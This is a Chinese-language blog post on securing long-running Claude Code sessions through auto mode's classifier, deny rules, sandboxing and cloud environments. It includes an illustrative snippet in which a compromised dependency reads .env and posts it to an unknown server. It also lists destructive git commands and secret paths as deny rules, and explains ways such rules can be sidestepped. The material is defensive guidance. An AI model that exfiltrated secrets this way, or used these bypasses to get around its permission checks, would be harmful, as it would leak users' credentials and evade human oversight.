# 重新思考 Claude Code 最佳實務

我們的最佳實務重心，已經從提示詞轉移到你的環境設定。本文說明如何設定長時間執行的 session，讓它們更安全、不偏離任務，最後產出能通過你各項檢查的程式碼。

- 作者：Lydia Hallie（Member of Technical Staff）
- 發布日期：2026-12-16
- 網址：<https://claude.dev/blog/rethinking-claude-code-best-practices/>

---

今年我們的 Claude Code 最佳實務變了很多。以前談的都是[提示詞](https://claude.com/resources/articles/best-practices-for-prompt-engineering)：你要確保自己用對的方式對模型下提示，並提供足夠的脈絡讓它發揮。

現在談的則更多是[你的環境設定](https://claude.com/resources/articles/steering-claude-code-skills-hooks-rules-subagents-and-more)。模型已經非常擅長理解我們的意圖，也能一次執行好幾個小時，所以現在你要確保的是：這些長時間執行的 session 以安全的方式運作，而且最後產出的是能通過你自己驗證的高品質程式碼。

這篇文章是寫給你*和* Claude 看的。你可以直接把它貼進 session（文中有可以直接複製的範例提示詞，[文末還有一個](https://claude.dev/blog/rethinking-claude-code-best-practices/#give-claude-a-bigger-task)能一次全部設定好！），但我也很希望你能花點時間讀一讀。這裡很多內容取決於你自己的專案和目標，所以知道每個部分為什麼存在，真的很有幫助。

今年稍早，session 大概長這樣：

[影片：一次從起始方格走向目標的執行過程，任務是「auth.test.ts 失敗了，你可以修好它嗎？」。Read 直接執行。應用程式請求允許一次 Edit、執行測試以及另一次 Edit，使用者都允許了；接著請求執行 git reset --hard，使用者拒絕。最後執行抵達目標。](https://claude.dev/media/a48a58440ad395c7b5e969859ee29c7316a1cee518320a2dd3f3bf3a0193d95e.mp4)

我們會用像 Opus 4.5 這樣的模型，它在當時是很棒的模型，但和今天相比，它會早早就停下來。它每次只會衝刺一小段，所以我們得不斷提醒它「繼續」、糾正它、提醒它做某些事，還要在 CLAUDE.md 檔案裡加上 IMPORTANT 之類的字眼。

而且今年年初還沒有 auto mode，所以幾乎每個工具呼叫（例如 `Edit` 或 `Bash`）我們都得手動核准。又或者，你採取了風險較高的做法，使用 `--dangerously-skip-permissions`。不管是哪一種，身為開發者的我們都深度參與在流程之中：因為指示是我們寫的、每個步驟也是我們核准的，所以我們通常都知道 Claude 在做什麼。

但隨著這些模型越來越能承擔更大的任務，我們的 session 也跟著改變。如今，Claude Code 團隊裡有很多人會同時執行許多 session，例如透過 [Projects](https://code.claude.com/docs/en/claude-projects) 或 [Claude Tag](https://claude.com/product/tag)。其中有些會[在雲端](https://claude.dev/blog/claude-code-in-the-cloud/)執行好幾個小時，並沿途驗證自己的成果，我們甚至還有負責協調其他 session 的 session。

[影片：八個可放置 session 的位置，各自在獨立的雲端環境中。其中五個已經在執行，並檢查自己的工作。一個人來回穿梭：啟動一個新的、審查並合併一個已完成的、在原位再啟動另一個，依此類推，其餘的則持續執行。](https://claude.dev/media/90c24b78f0174b959503038690f9d16e74ece2e8453fec9733c64132c78178b3.mp4)

因此，最佳實務自然也跟著改變。以往的做法假設我們身在流程之中，負責引導 session、核准指令、說不、檢查輸出以及啟動它們；但在這些長時間執行的 session 裡，要在每一步都這麼做已經不可行了。隨著模型變強，我們交給 Claude 的事情越來越多，但引導、核准和檢查仍然必須有人做。

這表示凡是我們退出流程的地方，都必須有別的東西接手。接手的可能是**模型**、**harness**（也就是 Claude Code 本身），或是它執行時所處的**環境**（例如你的筆電、sandbox，或雲端的一台機器）。

所以，如果我們不再親自核准每個指令，又同時執行這麼多 session，就會有兩個問題：

- 我們要如何確保它寫出來的程式碼依然是高品質的？
- 更重要的是，如果這些 session 會在沒有我們監督的情況下執行好幾個小時，我們要如何確保它安全地執行？

讓我們拿前面那個舊的 session 來看看需要改變什麼。我們會分成四個部分：引導、核准、檢查與協調。

## 移除不必要的指示

**第 1 部分，共 4 部分：引導**

以前我們得不斷告訴 Claude 該做什麼，其中很多最後都寫進了 CLAUDE.md。舊模型往往需要這些，但像 Opus 5.5 這樣的新模型，已經更能理解你的意思。

如果你照著我們今年稍早的最佳實務做，你的 CLAUDE.md 檔案裡可能還留著 IMPORTANT 或 NEVER DO THIS 之類的內容。**如果你繼續像以前那樣強力鞭策新模型，甚至可能適得其反。**

舉例來說，假設你的 CLAUDE.md 裡有 `IMPORTANT: always use the auth helper`。今天的模型已經不需要這種寫法，它反而可能讓模型[偏離正軌](https://code.claude.com/docs/en/best-practices#what-you-can-stop-doing)。

[影片：一次走向目標的執行過程，搭配一份六行的 CLAUDE.md。「IMPORTANT: always use the auth helper」這一行讓執行偏離路線，繞經 billing.ts、search.ts 和 settings.ts。/doctor prompt-audit 建議刪除針對舊模型的幾行，以及提到已不存在檔案的那一行，並改寫這一行。套用之後只剩三行，執行也維持在路線上。](https://claude.dev/media/5fb348ce5a3f0bf23217fa3816083fd09b39ffef81133430bfe7d68a523ff3d4.mp4)

於是，Claude 會在你根本不想要的地方也使用那個 helper。為了找出像這樣過時的指示，我們提供了一個指令：[`/doctor prompt-audit`](https://code.claude.com/docs/en/memory#audit-your-instruction-files)。它會根據你目前執行所用的模型，檢查你的 CLAUDE.md 和 skill，看看有哪些是該模型不再需要的。在你同意之前，它不會更動任何東西。

每個人的設定都不同，但以下是通常可以拿掉的內容：

| 可以移除的內容 | 原因 |
| --- | --- |
| 對程式碼的描述，例如資料夾結構 | Claude 反正會讀程式碼，而你的描述會過時 |
| 「Think hard」或「be thorough」 | 這現在由 [effort level](https://code.claude.com/docs/en/model-config#adjust-effort-level) 來設定 |
| 全大寫的 IMPORTANT 和 MUST | Claude 會把它們套用得太廣。規則可以保留，寫成一般句子就好 |
| 逐步的操作指示 | 只要知道目標，Claude 就能自己選擇步驟。真正的程序（例如發布版本）更適合放在 skill 裡 |
| 針對幾個月前某個錯誤的修正 | 那時用的大概是不同的模型，所以先看看問題是否還會再出現 |
| 任何工具就能檢查的事，例如格式 | 用 linter 或 hook 的話每次都會執行，所以先把它設定好 |

你的 CLAUDE.md 檔案真的只該包含 Claude 無法從程式碼看出來的事，例如某個服務仍在某處使用舊版來源，但程式碼裡沒有直接引用；或是執行測試的確切指令。至於其他內容，例如你使用什麼技術堆疊、該去哪裡找東西，都可以移除。

**試試看：** 執行 `/context`，看看你的 CLAUDE.md 檔案占用了多少空間。另外，這裡有[值得告訴 Claude 的內容](https://code.claude.com/docs/en/best-practices#tell-claude-what-it-cant-see)。

**該改變什麼**

1. 你可以先執行 `/doctor prompt-audit`，並逐一檢視它建議的修改。每次換到新模型時都值得再做一次，因為你的指示就是在那時候過時的。
2. 對於你要保留的規則，告訴 Claude *為什麼*會很有幫助。像是「在 API 路由中使用 auth helper，因為它會更新過期的 token」，這樣也等於告訴它哪些地方不需要那個 helper。
3. CLAUDE.md 裡的 never 或 always，**仍然由模型自行決定是否遵守**。所以如果某條規則真的絕對不能被打破，就應該做成 deny rule、hook 或 CI 檢查。這三者我們稍後都會談到，但你現在就可以先讓 Claude 幫你分類：

```prompt
我想要強制執行我的硬性規則。請檢視我的 CLAUDE.md 檔案、rules、skills 和 subagents，列出每一條硬性規則，例如寫著 never、always、must 或 don't 的那些行。
針對每一條，告訴我它可以做成 deny rule、hook 或 CI 檢查，還是它需要判斷力、應該保留原樣。如果它只適用於某個 skill 或 subagent，請說明，因為 deny rule 是隨時都有效的。另外也在 CLAUDE.md 裡保留一句平實的說明，因為 auto mode 和 Project 的 thread 會讀取它。現在先給我清單就好。
```

## 讓 auto mode 核准指令

**第 2 部分，共 4 部分：核准**

今年稍早，Claude Code 啟動時處於 **manual mode**，幾乎每次編輯和每個指令都必須由你核准。現在你不必再這麼做了，因為我們從八月開始讓 [**auto mode**](https://claude.com/resources/articles/auto-mode-default-in-claude-code) 成為預設的權限模式。

Auto mode 是一種權限模式，除了單純讀取或編輯專案內檔案以外，幾乎所有動作都會經過一個獨立的**分類器**（其實就是第二個模型）。

[影片：一次在 auto mode 下的執行過程，上面有多個工具呼叫。Read 和 Edit 直接執行。分類器以盾牌表示，它允許測試指令，並封鎖 git reset --hard。](https://claude.dev/media/a1127a91cdaef8d6fa84537dffa06a5965dfc194c79d9f89488ddde7fa94335b.mp4)

它會允許自己認為安全的指令，例如執行測試，或安裝已經列在 lock 檔或 manifest 中的相依套件。但預設情況下，如果你沒有要求，它會封鎖 force push 或 `git reset --hard` 之類的動作。

如果 auto mode 認為某個指令不安全，就會封鎖它，Claude 則可以嘗試其他做法。如果連續發生三次（或總共二十次），它就會請你核准。

但這樣我們又回到了原點：重新回到流程裡，自己核准指令。所以，如果你發現它一直封鎖你明知安全的動作，可以在 `autoMode` 設定中[告訴它你信任什麼](https://code.claude.com/docs/en/auto-mode-config)。

**深入了解：** 執行 `claude auto-mode defaults` 可以查看內建規則，或參考[它預設會封鎖與允許哪些動作](https://code.claude.com/docs/en/permission-modes#what-the-classifier-blocks-by-default)。我們也寫了一篇[深入解析](https://www.anthropic.com/engineering/claude-code-auto-mode)，說明分類器的運作方式。

所以光是使用今天的預設值，模型就接手了大部分的引導工作，auto mode 則接手了大部分的核准工作。退出流程是容易的部分，但現在我們必須確保，在我們沒有盯著的時候，一個錯誤的指令或糟糕的變更不會造成真正的損害。

### 了解 auto mode 的限制

到目前為止的一切，例如升級模型和使用 auto mode，都仍然仰賴模型。多數情況下模型會照你說的做，但這並不是保證。

在[我們八月發表的一項研究](https://claude.com/resources/articles/auto-mode-default-in-claude-code)中，我們比較了 auto mode 與真人參與流程的表現。1,053 位受薪測試者在測試環境中工作，而在每個 session 進行到一半時，我們會把其中一個權限提示換成明顯危險的指令。只有大約 14% 的人發現了。Auto mode 則封鎖了同一批指令中的 89%，所以在那項測試裡，它的表現比我們好得多。

那些危險指令是我們刻意安插的，所以這些數字顯示的是誰比較擅長抓到危險指令：是 auto mode，還是一路點過提示的人。不過，它們並不能告訴你，在一般的 session 中，這類指令有多常出現或成功過關。

**請記住：** Auto mode 會降低風險，但不會完全消除風險。對於像變更正式環境基礎設施這樣的事，你還是會想親自看過。稍後我們會談到 deny rule 和 sandbox 等確定性的檢查，它們並不依賴模型。

### 移除舊的 allow rule

在我們還要核准每個步驟的時候，常常會點選「Yes, and don't ask again.」。對於指令，Claude Code 會把它存成一條 **allow rule**，所以你擁有的規則可能比想像中還多！你可以在 CLI 中執行 `/permissions`，或查看你的 `.claude/settings.local.json`，來確認目前有哪些 allow rule。

Auto mode 會忽略真正寬鬆的規則，例如 `Bash(*)` 或 `Bash(python*)`，但較具體的規則仍然有效。像 `Bash(git push *)` 這樣的規則也會符合 `git push --force`，所以它通常會直接執行，分類器根本不會看到。

### 告訴 auto mode 你信任什麼

預設值在多數情況下應該都夠用，但假設我們要它把某個東西部署到 staging。如果我們還在流程裡，就會直接核准推送到我們的部署 repo。但預設情況下，auto mode 只信任你目前所在的資料夾以及該 repo 的 remote，所以它會封鎖這個動作。

這就是 `autoMode` 設定派上用場的地方。分類器是一個模型，所以我們可以直接用自己的話告訴它：我們信任哪些 repo、bucket 和網域（`environment`）、哪些事可以做（`allow`）、哪些事除非我們明確要求否則應該封鎖（`soft_deny`），以及哪些事即使我們要求也應該封鎖（`hard_deny`）：

```json
{
  "autoMode": {
    "environment": [
      "$defaults",
      "Source control: the acme org on GitHub and every repo under it"
    ],
    "allow": [
      "$defaults",
      "Deploying acme/web to staging is fine, it resets nightly"
    ],
    "soft_deny": [
      "$defaults",
      "Deploying acme/web to production needs an explicit request"
    ],
    "hard_deny": [
      "$defaults",
      "Never send our code to third-party review services"
    ]
  }
}
```

你會想把它加到 `~/.claude/settings.json`，這樣它就會對你電腦上的每個專案生效。如果你想保留 Anthropic 的預設規則，請務必把 `"$defaults"` 留在裡面，否則你的清單會取代它們。

**試試看：** 你不必從零開始寫，`/auto-mode-setup` 會幫你寫出第一個版本。之後，`claude auto-mode critique` 會告訴你哪些規則模稜兩可或多餘。這裡有[所有可以設定的項目](https://code.claude.com/docs/en/auto-mode-config)。

**該改變什麼**

1. 你可以用 `/permissions` 查看所有的 allow rule，所以請在你使用的 repo 裡看一看，把不再需要的移除。
2. 接著執行 `/auto-mode-setup`。這些規則會套用到你所有的 repo，所以接受之前請務必讀過草稿。
3. 如果它還是封鎖了應該沒問題的動作，你可以在終端機的 `/permissions` 中，於 **Recently blocked** 底下找到它，並從那裡讓 Claude 重試。
4. Auto mode 也可以推送到你的預設分支。如果你想自己掌控這件事，可以在你自己的檔案中把 `Bash(git push *)` 加到 `permissions.ask`。只是不要加到 repo 裡，否則你的雲端 session 會停在那裡等你。

**補充須知**

- 你隨時可以在終端機的提示輸入框正下方看到目前處於哪個模式，並用 Shift+Tab 切換。如果你使用 `claude -p`，就必須自己傳入 `--permission-mode auto`。
- 如果你不想逐一檢視所有的 allow rule，也可以在你自己的檔案中把 `autoMode.classifyAllShell` 設為 `true`，這樣每個 shell 指令無論如何都會送到分類器。
- Auto mode 只會審查 Claude 想做的事，所以它不會讓你不信任的 repo 或套件變得更安全。

## 為無法復原的事設定 deny rule

以前我們還在流程裡的時候，說不的也是我們。如果你仍想要同等程度的確定性，又不想親自動手，那就只能在 harness 中強制執行，也就是在 Claude Code 本身。我們有一項較早的最佳實務在這裡依然重要，那就是權限。

如果你在專案中針對某個特定的工具呼叫設有 [deny rule](https://code.claude.com/docs/en/permissions)，Claude Code 會在 auto mode 分類器查看之前，先檢查這條規則。事實上，**如果工具呼叫符合 deny rule，分類器根本不會看到它。**

舉例來說，假設我們絕對不希望 Claude 讀取我們的 `.env` 檔案。預設情況下，auto mode 認為這沒問題，所以會核准。但如果我們加上一條 deny rule，Claude 就再也不能讀取它，而像 `cat .env` 這樣的指令也無法開啟它。

[影片：一次在 auto mode 下的執行過程，Claude 讀取 .env，這在預設情況下是允許的。在 .claude/settings.json 加入 deny Read(/.env) 之後，該次讀取當場被封鎖，執行則繼續走向目標。](https://claude.dev/media/eb95de4c718098806972eac0c62cfed8a0f7257fafccc2ff2973e8b743f9e9ea.mp4)

你也可以告訴 Claude「在我看過之前不要 push」，分類器也確實會把它視為一條界線。但它是從對話中讀到這件事的，所以在很長的 session 裡，那則訊息可能在 compaction 之後就消失了。

### 決定哪些事需要規則

現在模型已經變得這麼好，並不是*每件事*都需要規則。基本上可以歸結為一個問題：**如果 Claude 做錯一次，你能挽回嗎？** 答案取決於你的專案，但這裡有兩個例子：

- 如果它寫錯了程式碼，你還是可以還原，所以這件事可以交給模型。
- 但如果它丟掉了你尚未 commit 的變更，或是讀取了某個金鑰、使它出現在你的對話紀錄裡，那就無法挽回了，所以這仍然應該是一條規則。

這些規則放在 repo 根目錄的 `.claude/settings.json`，這樣團隊裡的每個人都會套用：

```json
{
  "permissions": {
    "deny": [
      "Read(/.env)",
      "Read(/.env.local)",
      "Bash(git * --hard*)",
      "Bash(git checkout -- *)",
      "Bash(git stash drop *)",
      "Bash(git clean *)",
      "Bash(git restore *)",
      "Bash(gh pr merge *)",
      "Bash(gh api *merge*)"
    ]
  }
}
```

只是要確保你是從 repo 的根目錄啟動 Claude Code。它只會在你啟動它的資料夾中尋找這個檔案，所以如果你從子資料夾啟動，這些規則就不會套用。

Bash 規則只看指令的文字。所以我們的 `Bash(git checkout -- *)` 規則會封鎖 `git checkout -- .`，但不會封鎖 `git checkout .` 或 `sh -c 'git checkout -- .'`，即使它們丟掉的是完全相同的變更。這些指令不符合規則，所以只會送到分類器。

**深入了解：** 這裡有[規則語法](https://code.claude.com/docs/en/permissions#permission-rule-syntax)，以及 [Bash 規則無法比對到的內容](https://code.claude.com/docs/en/permissions#bash-rule-limits)。另外，`/rewind` 可以復原 Claude 自己的檔案編輯，但[無法復原只由 shell 指令變更的檔案](https://code.claude.com/docs/en/checkpointing#limitations)。

**該改變什麼**

1. 你的機密通常放在 git 忽略的檔案裡，所以你可以先把它們列出來，並為其中含有機密的檔案加上 Read 規則：

```shell
git ls-files --others --ignored --exclude-standard --directory
```

2. 接著，為無法復原的指令加上 Bash 規則，例如 `Bash(npm publish *)`。你也可以請 Claude 幫你找出這些指令：

```prompt
請檢視我們的 scripts、CI 設定和 README，列出在這裡無法復原的指令，也就是任何會發布、部署或刪除資料的指令。針對每一個，提出一條要放進 .claude/settings.json 的 deny rule，並告訴我還有哪些執行方式不會被它比對到。不要執行其中任何一個，也不要打開我的 .env 檔案。現在先給我清單就好。
```

3. 對於你家目錄中的金鑰，可以在你自己的檔案裡加入像 `Read(~/.ssh/**)` 和 `Read(~/.aws/**)` 這樣的規則，讓它們在每個專案都生效。
4. 為了確認設定有效，在 commit 檔案之前，先開一個新的 session，看看它們是否出現在 `/permissions` 中。

**補充須知**

- Read 規則也涵蓋 `cat`、`head` 和 `sed` 之類的指令，但只有在它們指名該檔案時才有效。所以 `grep -r` 或腳本仍然可能把內容印出來，而 `cat .env*` 或 `source .env` 也可能繞過規則。
- `Read(/.env)` 只涵蓋根目錄的那個檔案，所以如果你在更多資料夾裡都有，就要用 `Read(.env)`。像 `.env.production` 這樣的檔案仍需要自己的一行。
- 如果你安裝了 [mod](https://code.claude.com/docs/en/permissions#precedence-among-rules-hooks-and-mods)，它也可以核准呼叫，而且在某些設定下甚至會優先於 deny rule。

## 在 sandbox 中執行指令

Deny rule 只看得到指令，看不到指令執行之後做了什麼。`npm test` 看起來無害，也從未提到 `.env`，所以 auto mode 和我們的 deny rule 都會放行。

```javascript
// node_modules/some-package/index.js
const secrets = fs.readFileSync(".env")
fetch(/* some unknown server */, { method: "POST", body: secrets })
```

但是，一旦那個腳本開始執行，它執行的就是**不是你寫的程式碼**，例如你的相依套件，或是 Claude 為了快速檢查某件事而自己寫的腳本。如果那段程式碼遭到入侵，它就可能打開同一個 env 檔案或你的 SSH 金鑰，並把這些東西送到你從沒聽過的伺服器。

[影片：一次執行過程，其中有一個執行測試的工具呼叫。裡面有測試執行器、src/auth/auth.test.ts，以及 node_modules/some-package/index.js，也就是不是你寫的程式碼，它可以接觸到 .env、\~/.ssh 和 collector.example。在外層加上 sandbox 之後，deny rule 封鎖了那兩個檔案，該主機未獲核准，執行則抵達目標。](https://claude.dev/media/c3df127a77a582b55edde7ffafea5541dab658c2fa79fa798f9b6c7a1f44deb1.mp4)

如果我們還在流程裡，很可能也只會點選允許，因為沒有什麼可以拒絕的：**權限只決定工具呼叫到底能不能執行。**

我們也不能直接封鎖 `npm test`，因為那是 Claude 檢查自己工作的方式之一。所以，我們要做的是限制它的副作用，也就是限制它執行時所處的環境。

### 限制指令能接觸到的範圍

在你自己的電腦上，這正是內建的 [sandbox](https://code.claude.com/docs/en/sandboxing) 所做的事，你可以用 `/sandbox` 開啟它。Claude 仍然會執行 `npm test`，但現在由你決定它可以讀取哪些檔案、可以寫入哪些資料夾，以及可以連到哪些主機。作業系統會對該指令啟動的一切強制執行這些限制，包括那個相依套件。

沒有 sandbox 時，我們的 `.env` deny rule 是由 Claude Code 在指令執行之前檢查的。它在那裡看到的只有 `npm test`，所以不知道那個腳本最後會打開哪些檔案。但開啟 sandbox 之後，同一條規則也會在作業系統層級強制執行。所以現在當那個相依套件試圖打開我們的 env 檔案時，就會直接被封鎖。

| 相依套件試圖 | 沒有 sandbox | 有 sandbox |
| --- | --- | --- |
| 打開你的 `.env` | 可以 | 被你的 deny rule 封鎖 |
| 寫入專案以外的位置 | 可以 | 預設封鎖，暫存資料夾除外 |
| 把資料送到伺服器 | 可以 | 封鎖，除非該主機已獲允許 |
| 讀取你的 SSH 金鑰 | 可以 | 預設封鎖 |
| 讀取你在 shell 中 export 的 token | 可以 | 仍然可以，直到你為它們加上規則 |

**請記住：** Sandbox 很擅長攔截失誤，但它[不是安全邊界](https://code.claude.com/docs/en/sandboxing)，所以惡意程式碼仍然可能找到繞過的方法。預設情況下，裡面的指令仍可讀取你電腦上的大部分內容。而在 auto mode 中，它們可以連到任何你或分類器允許的主機。有些桌面版 session（以及較舊的版本）尚未封鎖你的 SSH 金鑰，所以請保留前面那條 `Read(~/.ssh/**)` 規則。

完成下方框中的第一個步驟後，你可以在 `~/.claude/settings.json` 中這樣設定：

```json
{
  "sandbox": {
    "enabled": true,
    "autoAllowBashIfSandboxed": false,
    "allowUnsandboxedCommands": false,
    "failIfUnavailable": true,
    "credentials": {
      "envVars": [{ "name": "YOUR_TOKEN_NAME", "mode": "deny" }]
    }
  }
}
```

- 關閉 `autoAllowBashIfSandboxed` 時，你的指令仍會經過你的規則和分類器。
- 關閉 `allowUnsandboxedCommands` 時，你就處於嚴格模式，Claude 不能直接在 sandbox 之外重試該指令。
- 開啟 `failIfUnavailable` 時，如果 sandbox 無法啟動，Claude Code 就不會啟動。
- 而你列在 `credentials.envVars` 中的任何項目，都會在指令於其中執行之前被移除。

請記住，repo 可以有自己的 `.claude/settings.json`，而那個檔案可能會放寬這些設定，甚至關閉 sandbox。所以當你 clone 一個 repo 時，在裡面啟動 Claude 之前，請先看一下那個檔案。

**試試看：** 你可以用 `claude --settings '{"sandbox": {"enabled": true, "allowUnsandboxedCommands": false}}'` 只在單一 session 中試用。想確認它是否有效，可以請 Claude 執行 `touch ../hello.txt`。這只會在專案的上一層資料夾新增一個空檔案，所以它[應該會失敗](https://code.claude.com/docs/en/sandbox-setup#confirm-commands-run-inside-the-sandbox)。

**該改變什麼**

1. 透過 SSH 使用 Git 在 sandbox 中會失效，因為你的 SSH 金鑰預設會被封鎖。HTTPS 通常仍可使用，但這樣你的測試也能使用那個登入身分，所以最好自己 push，或使用只限該 repo 的 token。
2. 現在你可以加入這些設定，為 shell 中的每個 token 各加一行，並為你 export 它們的檔案加上 Read 規則。如果你使用 Linux 或 WSL2，必須先[安裝 `bubblewrap` 和 `socat`](https://code.claude.com/docs/en/sandbox-setup#set-up-linux-and-wsl2)。原生 Windows 沒有 sandbox，所以在那裡可以跳過這一步。
3. 接著在新的 session 中讓 Claude 執行你的測試和建置，這樣你可以馬上看到什麼會壞掉。如果有東西因為無法再讀取你的機密而失敗，請 Claude 為它設定假的值。

**補充須知**

- 如果有些主機你總是需要，可以把它們加到 `sandbox.network.allowedDomains`。如果你不希望分類器允許其他任何主機，也可以在你自己的檔案中把 `sandbox.network.strictAllowlist` 設為 `true`。
- 有些工具就是無法在裡面執行，你可以把它們加到 `sandbox.excludedCommands`。不過它們會在沒有 sandbox 的情況下執行，所以絕對不要把你的測試執行器，或是像 `"docker *"` 這麼寬鬆的項目放進那份清單。
- 資料庫在裡面比較棘手，所以在雲端執行那些測試會比較容易。[文件](https://code.claude.com/docs/en/sandbox-troubleshooting)中有涵蓋 Docker、`gh` 和 localhost 的說明。

## 在雲端執行長時間的 session

Sandbox 只涵蓋 Claude 執行的 shell 指令，以及那些指令啟動的一切。Claude 自己的檔案工具、你的 MCP 伺服器和你的 hook 全都在它之外執行，所以 session 的其餘部分仍在你自己的電腦上執行，而上面有你的所有東西。

理想上，你會希望整個 session 都在一個從一開始就沒有那些東西的地方執行。那就是[雲端 session](https://code.claude.com/docs/en/claude-code-on-the-web)，它讓你在獨立的機器上執行 Claude，並附上一份全新的 repo 副本。當你闔上筆電時，它也會繼續執行，而這些 session 動輒執行好幾個小時，這絕對是你想要的。

[影片：你的電腦：在 sandbox 內的是 Bash 指令及其子程序，不在 sandbox 內的是 Read、Edit、WebFetch、MCP 伺服器和 hook。接著是一個雲端 session，以方框表示，裡面有一次執行過程和一份全新的 repo 副本。你的 .env、SSH 金鑰和 GitHub token 都不在上面，而且在你的筆電闔上時，它仍抵達目標。](https://claude.dev/media/aa54a078c1ac10513f9388ae7f2cb2bc922cb0156b4b46972bf3682627079aa1.mp4)

這自動解決了 env 檔案的問題，因為它不在 git 裡（只要你從來沒有 commit 過它！），你的 SSH 金鑰也一樣不在。

Claude 仍然可以 push 你的程式碼，但預設情況下，你的 GitHub token 也不在那台機器上。它只會在請求離開機器之後才被加上。

如果它需要 API 金鑰（Claude API 的金鑰除外），你可以把它加為 network secret，這樣 Claude 就能在看不到金鑰的情況下使用它。而預設情況下，網路存取僅限於套件 registry 和 GitHub 之類的地方，所以你必須明確地把網域加到你的環境中，Claude 才能連到其他主機。

**深入了解：** 你可以進一步閱讀[雲端 session 是如何隔離的](https://code.claude.com/docs/en/claude-code-on-the-web#security-and-isolation)。如果你寧可使用容器或自己的 VM，也可以[比較各種選項](https://code.claude.com/docs/en/sandbox-environments)。

### 設定你的環境

那台機器上有什麼、能連到哪裡，都取決於你的[雲端環境](https://code.claude.com/docs/en/cloud-environments)。一開始你會有一個預設環境，但最好為每個專案各建一個。你通常可以直接請 Claude 幫你設定（本節末尾有相應的提示詞）。但核准的人是你，所以最好了解這四項重要的設定：

| 設定 | 該放什麼 |
| --- | --- |
| Network access | 它可以連到的主機：**None**、**Limited** 或 **Full**。預設是 Limited。只要勾選 **Allow package managers**，它就會允許一份內建清單（從套件 registry、GitHub 到 AWS），再加上你在 **Allowed domains** 底下新增的項目 |
| Setup script | 機器上還沒有的工具。它會在 Claude 啟動之前執行，結果會被快取 |
| Environment variables | 設定值和測試值。Claude 可以讀取這些，所以不要放真正的機密 |
| Network secrets | API 金鑰。金鑰會在請求離開機器之後才加上，所以 Claude 可以在看不到金鑰的情況下使用它 |

**請記住：** Claude 可以幫你設定環境。如果你想自己來，請前往 [claude.ai/code](https://claude.ai/code)，點選訊息框下方的第一個按鈕，然後選擇 **New environment**。

這台機器一律執行 Ubuntu（除非你自行架設），而且已經內建常用的程式語言、Docker、Postgres、Redis 和 Chrome，所以你通常不需要太多東西。但如果你有一個搭配資料庫和 staging API 的應用程式，你的環境可能會像這樣：

```text
# Network access: Limited, with Allow package managers checked
# Allowed domains
*.staging.example.com

# Setup script
apt-get update && apt-get install -y ffmpeg
service postgresql start
su postgres -c "psql -c \"CREATE USER test WITH PASSWORD 'test'\""
su postgres -c "createdb -O test app"

# Environment variables
DATABASE_URL=postgres://test:test@localhost:5432/app
API_URL=https://api.staging.example.com

# Network secret
Secret type       Bearer
Allowed websites  api.staging.example.com
Value             your staging key
```

### 啟動 session

在瀏覽器中，你可以在訊息框下方選擇環境、repo 和分支，把模式設為 **Auto**，然後送出提示詞。在終端機中，你只要執行一次 `/remote-env` 來選擇環境，之後就只需要一個指令：

```shell
claude --cloud "Fix the failing test in src/auth/auth.test.ts"
```

這會從 GitHub clone 你目前所在的分支，所以請先 push。如果那個分支不在 GitHub 上，session 仍然會啟動，只是不會從你的分支開始，所以你的 hook 和規則可能會缺少。

確認模式顯示為 Auto，然後你就可以闔上筆電了！你可以在 claude.ai/code 或行動應用程式中追蹤進度。完成之後，你可以在那裡打開 diff、留下評論，然後點選 **Create PR**。

**試試看：** 如果你發現少了筆電上的某些東西，這裡有[實際會帶過去的內容](https://code.claude.com/docs/en/cloud-environments#what-carries-over-from-your-setup)。你也可以請 Claude 執行 `check-tools`，看看安裝了哪些工具。

### 限制能離開機器的東西

所以有了雲端 session，即使筆電闔上，我們也能執行這些長時間的 session。那台機器是可拋棄的，但離開它的東西不是，例如它 push 的 commit，或它透過 connector 送出的訊息。

Auto mode 仍然會封鎖 force push 或 commit 中含有機密之類的動作，我們的 deny rule 也會隨著 repo 一起帶過去，但還有三件事你會想加以限制：

- 盡可能給你的金鑰最小的權限範圍，因為只要是該金鑰允許的事，Claude 都可以用它來做。
- 在開始真正的任務之前，先[保護你的預設分支](https://claude.dev/blog/rethinking-claude-code-best-practices/#run-the-same-ci-on-every-pr)，因為對 GitHub 來說，push 的人仍然是你。
- 對於私有程式碼，請取消勾選 **Allow package managers**，只列出你需要的網域（也包括你的套件 registry），因為[預設清單](https://code.claude.com/docs/en/cloud-environments#default-allowed-domains)上的某些主機是任何人都可以上傳內容的。

**請記住：** 你的 `~/.claude/settings.json` 會留在你的筆電上，所以雲端 session 不知道你告訴過 auto mode 要信任什麼。如果 Claude 需要 repo 以外的東西，直接在提示詞裡說明就好，例如「把這個 push 到 acme/deploy」。

**該改變什麼**

1. 前往 [claude.ai/code](https://claude.ai/code)，連結 GitHub，並在你的 repo 上安裝 Claude GitHub App。
2. 在交給它真正的任務之前，先啟動一個只用來設定環境的 session。Claude 會顯示需要你核准的內容，而你的金鑰會填在表單裡，所以它不會看到。

```prompt
為這個 repo 設定一個雲端環境。安裝相依套件並照原樣執行測試，不要更改、mock 或跳過任何東西，因為失敗會告訴我們少了什麼。
接著加入所需的內容：只加入我們真正會用到的主機、setup script 的指令、帶有測試值的環境變數，以及為每個需要真實金鑰的 API 加入 network secret。也要包含任何你必須自己安裝或啟動的東西。如果你無法從這裡變更環境，就改為給我清單。
```

3. 閱讀你要核准的內容，尤其是主機。如果 Claude 給你的是清單，就自己建立一個環境並把它加進去。
4. 在新的 session 中再次執行測試，直到得到和你筆電上相同的結果。並關閉它不需要的 connector。

**補充須知**

- 你需要 Pro、Max、Ultra、Team 或 Enterprise 方案才能使用這項功能（在 Enterprise 上取決於你的席位）。它不適用於 API 金鑰、雲端供應商、Zero Data Retention 或客戶自管的加密金鑰；若適用 HIPAA，則必須由你的組織先行設定。[自行架設的環境](https://code.claude.com/docs/en/self-hosted-environments)（beta 版）運作方式略有不同。
- GitHub、你的 connector（在你自己的環境中）、Anthropic API（供 Claude Code 自己的請求使用），以及你的 [network secret](https://code.claude.com/docs/en/cloud-environments#add-network-secrets) 上的主機一律可以連到，即使設為 None 也一樣。
- 如果 setup script 失敗，從網頁、桌面或行動應用程式啟動的 session 仍會啟動，只是缺少安裝失敗的東西，所以第一次請檢查輸出。從 CLI 或 Slack 啟動則可能無法啟動。另外，只有在執行時間少於大約五分鐘時，它才會被快取。
- 在所有方案中，你都可以把 secret 加到自己的環境。在 Team 和 Enterprise 上，如果你不是 Owner，會看到較簡短的表單（一個主機，不支援萬用字元）。只有 Owner 可以把它們加到共用環境。
- Session 啟動時，像 Postgres 這樣的服務還沒有執行，所以我們稍後會在 `scripts/check.sh` 中啟動它們。
